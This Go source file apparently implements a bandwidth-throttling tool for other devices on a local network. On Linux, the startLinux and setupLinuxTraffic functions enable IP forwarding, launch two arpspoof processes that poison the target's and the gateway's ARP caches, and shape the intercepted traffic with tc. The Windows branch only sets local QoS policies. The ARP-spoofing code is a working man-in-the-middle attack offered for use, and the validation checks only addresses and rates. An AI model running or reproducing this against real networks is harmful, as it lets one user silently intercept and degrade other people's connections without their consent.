package throttle

import (
	"context"
	"errors"
	"fmt"
	"io"
	"net"
	"os"
	"os/exec"
	"regexp"
	"runtime"
	"strings"
	"sync"
	"time"
)

var (
	ErrSessionRunning = errors.New("a limit session is already running")
	ErrNoSession      = errors.New("no limit session is running")
)

type Manager struct {
	mu                sync.Mutex
	session           *Session
	targetSpoof       *exec.Cmd
	routerSpoof       *exec.Cmd
	stopMonitor       chan struct{}
	monitorDone       chan struct{}
	ipForwardPrevious string
}

func NewManager() *Manager {
	return &Manager{}
}

func (m *Manager) Capabilities() Capabilities {
	return DetectCapabilities()
}

func (m *Manager) Current() *Session {
	m.mu.Lock()
	defer m.mu.Unlock()
	return cloneSession(m.session)
}

func (m *Manager) Start(ctx context.Context, req StartRequest) (*Session, error) {
	if err := validateStartRequest(req); err != nil {
		return nil, err
	}

	capabilities := DetectCapabilities()
	if !capabilities.LimitSupported {
		if capabilities.Reason == "" {
			capabilities.Reason = "This host is not ready for traffic shaping."
		}
		return nil, errors.New(capabilities.Reason)
	}

	m.mu.Lock()
	if m.session != nil && (m.session.State == "starting" || m.session.State == "running") {
		m.mu.Unlock()
		return nil, ErrSessionRunning
	}

	session := &Session{
		ID:        fmt.Sprintf("%d", time.Now().UnixNano()),
		State:     "starting",
		Interface: req.Interface,
		GatewayIP: req.GatewayIP,
		TargetIP:  req.TargetIP,
		TargetMAC: strings.ToLower(req.TargetMAC),
		LimitMbps: req.LimitMbps,
		StartedAt: time.Now(),
		Message:   "Preparing traffic shaping",
	}
	m.session = session
	m.mu.Unlock()

	switch runtime.GOOS {
	case "linux":
		return m.startLinux(ctx, req)
	case "windows":
		return m.startWindows(ctx, req)
	default:
		err := errors.New("traffic shaping is not implemented for " + runtime.GOOS)
		m.markFailed(err)
		return nil, err
	}
}

func (m *Manager) startLinux(ctx context.Context, req StartRequest) (*Session, error) {
	if err := m.setupLinuxTraffic(ctx, req); err != nil {
		m.markFailed(err)
		_ = m.cleanupLinuxTraffic(context.Background(), req.Interface)
		return nil, err
	}

	targetSpoof := exec.Command("arpspoof", "-i", req.Interface, "-t", req.TargetIP, req.GatewayIP)
	routerSpoof := exec.Command("arpspoof", "-i", req.Interface, "-t", req.GatewayIP, req.TargetIP)
	targetSpoof.Stdout = io.Discard
	targetSpoof.Stderr = io.Discard
	routerSpoof.Stdout = io.Discard
	routerSpoof.Stderr = io.Discard

	if err := targetSpoof.Start(); err != nil {
		m.markFailed(err)
		_ = m.cleanupLinuxTraffic(context.Background(), req.Interface)
		return nil, fmt.Errorf("start target ARP spoof: %w", err)
	}
	if err := routerSpoof.Start(); err != nil {
		_ = killCommand(targetSpoof)
		m.markFailed(err)
		_ = m.cleanupLinuxTraffic(context.Background(), req.Interface)
		return nil, fmt.Errorf("start router ARP spoof: %w", err)
	}

	stopMonitor := make(chan struct{})
	monitorDone := make(chan struct{})

	m.mu.Lock()
	m.targetSpoof = targetSpoof
	m.routerSpoof = routerSpoof
	m.stopMonitor = stopMonitor
	m.monitorDone = monitorDone
	m.session.State = "running"
	m.session.Message = "Limit session active"
	clone := cloneSession(m.session)
	m.mu.Unlock()

	go m.monitor(req.Interface, stopMonitor, monitorDone)
	return clone, nil
}

func (m *Manager) startWindows(ctx context.Context, req StartRequest) (*Session, error) {
	m.mu.Lock()
	sessionID := m.session.ID
	m.session.Message = "Creating Windows QoS policies"
	m.mu.Unlock()

	if err := m.setupWindowsTraffic(ctx, req, sessionID); err != nil {
		m.markFailed(err)
		_ = m.cleanupWindowsTraffic(context.Background(), sessionID)
		return nil, err
	}

	m.mu.Lock()
	m.session.State = "running"
	m.session.Message = "Windows QoS policy active"
	m.session.CurrentMbps = req.LimitMbps
	clone := cloneSession(m.session)
	m.mu.Unlock()

	return clone, nil
}

func (m *Manager) Stop(ctx context.Context) (*Session, error) {
	m.mu.Lock()
	if m.session == nil || (m.session.State != "running" && m.session.State != "starting" && m.session.State != "failed") {
		m.mu.Unlock()
		return nil, ErrNoSession
	}

	if m.session.State == "running" || m.session.State == "starting" {
		m.session.State = "stopping"
		m.session.Message = "Restoring network state"
	}

	iface := m.session.Interface
	sessionID := m.session.ID
	targetSpoof := m.targetSpoof
	routerSpoof := m.routerSpoof
	stopMonitor := m.stopMonitor
	monitorDone := m.monitorDone
	m.stopMonitor = nil
	m.monitorDone = nil
	m.targetSpoof = nil
	m.routerSpoof = nil
	m.mu.Unlock()

	if stopMonitor != nil {
		close(stopMonitor)
	}
	if monitorDone != nil {
		select {
		case <-monitorDone:
		case <-time.After(2 * time.Second):
		}
	}

	_ = killCommand(targetSpoof)
	_ = killCommand(routerSpoof)

	var cleanupErr error
	switch runtime.GOOS {
	case "linux":
		cleanupErr = m.cleanupLinuxTraffic(ctx, iface)
	case "windows":
		cleanupErr = m.cleanupWindowsTraffic(ctx, sessionID)
	}

	m.mu.Lock()
	now := time.Now()
	m.session.State = "stopped"
	m.session.StoppedAt = &now
	m.session.Message = "Target connection restored"
	if cleanupErr != nil {
		m.session.LastError = cleanupErr.Error()
	}
	clone := cloneSession(m.session)
	m.mu.Unlock()

	return clone, cleanupErr
}

func (m *Manager) setupLinuxTraffic(ctx context.Context, req StartRequest) error {
	previous, err := os.ReadFile("/proc/sys/net/ipv4/ip_forward")
	if err == nil {
		m.mu.Lock()
		m.ipForwardPrevious = strings.TrimSpace(string(previous))
		m.mu.Unlock()
	}

	if err := os.WriteFile("/proc/sys/net/ipv4/ip_forward", []byte("1\n"), 0o644); err != nil {
		return fmt.Errorf("enable IP forwarding: %w", err)
	}

	_ = runCommand(ctx, "tc", "qdisc", "del", "dev", req.Interface, "root")

	limitKbit := fmt.Sprintf("%.0fkbit", req.LimitMbps*1000)
	commands := [][]string{
		{"tc", "qdisc", "add", "dev", req.Interface, "root", "handle", "1:", "htb", "default", "99"},
		{"tc", "class", "add", "dev", req.Interface, "parent", "1:", "classid", "1:99", "htb", "rate", "1000mbit"},
		{"tc", "class", "add", "dev", req.Interface, "parent", "1:", "classid", "1:10", "htb", "rate", limitKbit, "burst", "10k"},
		{"tc", "filter", "add", "dev", req.Interface, "parent", "1:", "protocol", "ip", "prio", "1", "u32", "match", "ip", "dst", req.TargetIP + "/32", "flowid", "1:10"},
		{"tc", "filter", "add", "dev", req.Interface, "parent", "1:", "protocol", "ip", "prio", "2", "u32", "match", "ip", "src", req.TargetIP + "/32", "flowid", "1:10"},
	}

	for _, command := range commands {
		if err := runCommand(ctx, command[0], command[1:]...); err != nil {
			return err
		}
	}
	return nil
}

func (m *Manager) cleanupLinuxTraffic(ctx context.Context, iface string) error {
	var cleanupErr error
	if iface != "" {
		if err := runCommand(ctx, "tc", "qdisc", "del", "dev", iface, "root"); err != nil {
			cleanupErr = err
		}
	}

	m.mu.Lock()
	previous := m.ipForwardPrevious
	m.ipForwardPrevious = ""
	m.mu.Unlock()

	if previous == "" {
		previous = "0"
	}
	if err := os.WriteFile("/proc/sys/net/ipv4/ip_forward", []byte(previous+"\n"), 0o644); err != nil && cleanupErr == nil {
		cleanupErr = fmt.Errorf("restore IP forwarding: %w", err)
	}
	return cleanupErr
}

func (m *Manager) setupWindowsTraffic(ctx context.Context, req StartRequest, sessionID string) error {
	downloadPolicy, uploadPolicy := windowsPolicyNames(sessionID)
	bits := uint64(req.LimitMbps * 1_000_000)
	if bits == 0 {
		bits = 1
	}

	targetPrefix := req.TargetIP + "/32"
	script := strings.Join([]string{
		"$ErrorActionPreference = 'Stop'",
		"$bits = " + fmt.Sprintf("%d", bits),
		"$target = '" + psQuote(targetPrefix) + "'",
		"$download = '" + psQuote(downloadPolicy) + "'",
		"$upload = '" + psQuote(uploadPolicy) + "'",
		"Remove-NetQosPolicy -Name $download -PolicyStore ActiveStore -Confirm:$false -ErrorAction SilentlyContinue | Out-Null",
		"Remove-NetQosPolicy -Name $upload -PolicyStore ActiveStore -Confirm:$false -ErrorAction SilentlyContinue | Out-Null",
		"New-NetQosPolicy -Name $download -PolicyStore ActiveStore -IPDstPrefixMatchCondition $target -ThrottleRateActionBitsPerSecond $bits | Out-Null",
		"New-NetQosPolicy -Name $upload -PolicyStore ActiveStore -IPSrcPrefixMatchCondition $target -ThrottleRateActionBitsPerSecond $bits | Out-Null",
	}, "\n")

	if err := runPowerShell(ctx, script); err != nil {
		return fmt.Errorf("create Windows QoS policy: %w", err)
	}
	return nil
}

func (m *Manager) cleanupWindowsTraffic(ctx context.Context, sessionID string) error {
	if sessionID == "" {
		return nil
	}
	downloadPolicy, uploadPolicy := windowsPolicyNames(sessionID)
	script := strings.Join([]string{
		"$ErrorActionPreference = 'Continue'",
		"$names = @('" + psQuote(downloadPolicy) + "', '" + psQuote(uploadPolicy) + "')",
		"foreach ($name in $names) { Remove-NetQosPolicy -Name $name -PolicyStore ActiveStore -Confirm:$false -ErrorAction SilentlyContinue | Out-Null }",
	}, "\n")
	if err := runPowerShell(ctx, script); err != nil {
		return fmt.Errorf("remove Windows QoS policy: %w", err)
	}
	return nil
}

func windowsPolicyNames(sessionID string) (string, string) {
	base := "Throtgo-" + sanitizePolicyName(sessionID)
	return base + "-Download", base + "-Upload"
}

func sanitizePolicyName(value string) string {
	var builder strings.Builder
	for _, char := range value {
		if char >= 'a' && char <= 'z' || char >= 'A' && char <= 'Z' || char >= '0' && char <= '9' || char == '-' {
			builder.WriteRune(char)
		}
	}
	if builder.Len() == 0 {
		return fmt.Sprintf("%d", time.Now().UnixNano())
	}
	return builder.String()
}

func (m *Manager) monitor(iface string, stop <-chan struct{}, done chan<- struct{}) {
	defer close(done)

	ticker := time.NewTicker(time.Second)
	defer ticker.Stop()

	var previousBytes uint64
	previousTime := time.Now()
	for {
		select {
		case <-stop:
			return
		case <-ticker.C:
			stats, err := readTCStats(context.Background(), iface)
			m.mu.Lock()
			if m.session != nil && m.session.Interface == iface && m.session.State == "running" {
				if err != nil {
					m.session.LastError = err.Error()
				} else {
					now := time.Now()
					elapsed := now.Sub(previousTime).Seconds()
					if elapsed > 0 && stats.bytes >= previousBytes {
						m.session.CurrentMbps = float64(stats.bytes-previousBytes) * 8 / elapsed / 1_000_000
					}
					previousBytes = stats.bytes
					previousTime = now
					m.session.TotalBytes = stats.bytes
					m.session.Packets = stats.packets
					m.session.Overlimits = stats.overlimits
					if stats.packets > 0 {
						m.session.Message = "Traffic is passing through the limit class"
					} else {
						m.session.Message = "Waiting for target traffic"
					}
				}
			}
			m.mu.Unlock()
		}
	}
}

type tcStats struct {
	bytes      uint64
	packets    uint64
	overlimits uint64
}

func readTCStats(ctx context.Context, iface string) (tcStats, error) {
	out, err := runCommandOutput(ctx, "tc", "-s", "class", "show", "dev", iface)
	if err != nil {
		return tcStats{}, err
	}

	lines := strings.Split(out, "\n")
	statsPattern := regexp.MustCompile(`Sent\s+(\d+)\s+bytes\s+(\d+)\s+pkt.*overlimits\s+(\d+)`)
	for i, line := range lines {
		if !strings.Contains(line, "1:10") {
			continue
		}
		for j := i + 1; j < len(lines) && j <= i+4; j++ {
			match := statsPattern.FindStringSubmatch(lines[j])
			if len(match) != 4 {
				continue
			}
			return tcStats{
				bytes:      parseUint(match[1]),
				packets:    parseUint(match[2]),
				overlimits: parseUint(match[3]),
			}, nil
		}
	}
	return tcStats{}, errors.New("tc stats for limit class are not available yet")
}

func validateStartRequest(req StartRequest) error {
	if req.Interface == "" {
		return errors.New("interfaceName is required")
	}
	if net.ParseIP(req.GatewayIP) == nil {
		return errors.New("gatewayIp must be a valid IPv4 address")
	}
	if net.ParseIP(req.TargetIP) == nil {
		return errors.New("targetIp must be a valid IPv4 address")
	}
	if req.TargetIP == req.GatewayIP {
		return errors.New("gateway cannot be throttled")
	}
	if req.LimitMbps <= 0 || req.LimitMbps > 1000 {
		return errors.New("limitMbps must be between 0 and 1000")
	}
	return nil
}

func runCommand(ctx context.Context, name string, args ...string) error {
	_, err := runCommandOutput(ctx, name, args...)
	return err
}

func runCommandOutput(ctx context.Context, name string, args ...string) (string, error) {
	commandCtx, cancel := context.WithTimeout(ctx, commandTimeout())
	defer cancel()

	cmd := exec.CommandContext(commandCtx, name, args...)
	out, err := cmd.CombinedOutput()
	if err != nil {
		text := strings.TrimSpace(string(out))
		if text == "" {
			text = err.Error()
		}
		return "", fmt.Errorf("%s %s: %s", name, strings.Join(args, " "), text)
	}
	return string(out), nil
}

func runPowerShell(ctx context.Context, script string) error {
	commandCtx, cancel := context.WithTimeout(ctx, commandTimeout())
	defer cancel()

	cmd := exec.CommandContext(
		commandCtx,
		"powershell",
		"-NoProfile",
		"-ExecutionPolicy",
		"Bypass",
		"-Command",
		script,
	)
	out, err := cmd.CombinedOutput()
	if err != nil {
		text := strings.TrimSpace(string(out))
		if text == "" {
			text = err.Error()
		}
		return errors.New(text)
	}
	return nil
}

func psQuote(value string) string {
	return strings.ReplaceAll(value, "'", "''")
}

func killCommand(cmd *exec.Cmd) error {
	if cmd == nil || cmd.Process == nil {
		return nil
	}
	_ = cmd.Process.Kill()
	return cmd.Wait()
}

func (m *Manager) markFailed(err error) {
	m.mu.Lock()
	defer m.mu.Unlock()
	if m.session == nil {
		return
	}
	now := time.Now()
	m.session.State = "failed"
	m.session.StoppedAt = &now
	m.session.LastError = err.Error()
	m.session.Message = "Limit session failed before it became active"
}

func cloneSession(session *Session) *Session {
	if session == nil {
		return nil
	}
	clone := *session
	return &clone
}

func parseUint(value string) uint64 {
	var out uint64
	for _, char := range value {
		if char < '0' || char > '9' {
			break
		}
		out = out*10 + uint64(char-'0')
	}
	return out
}
